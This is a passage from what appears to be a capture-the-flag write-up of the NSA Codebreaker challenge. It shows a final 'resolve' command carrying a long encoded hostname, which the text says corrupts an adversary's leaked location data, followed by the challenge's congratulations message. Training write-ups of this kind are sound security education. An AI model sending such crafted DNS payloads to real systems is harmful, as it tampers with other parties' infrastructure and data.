resolve "xH9VTTNG8FCNSIEMVI3BVSTD538824EI0DNNEUOVTR6I0GHQJADRVD8AJMMU2MQ.xPSKV0U0EBFN9C238PETTI4F6231UPP6RQ2192A4AAR6L8EBV55IL9GQR8PHKRP.xM9Ozxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx.net-vwit67xv"
```

Submitting this solves the task and finally completes the entire challenge.

### Result

> CONGRATULATIONS!<br><br>
The operations was a success. By corrupting the collected location data and stopping the leak, the adversary now has no idea where our JCTVs are located. Without this information, they are denied critical operational intelligence regarding our military assets.<br><br>
GA rollbacked back the changes to the firmware and has locked down their network.<br><br>
DIRNSA briefed the President on your work and how you completely mitigated the impact of the breach.<br><br>
Great work by the next generation of cybersecurity professionals working at the NSA. Through your dedication, skills, and teamwork; NSA guaranteed the US military’s advantage on the battlefield.
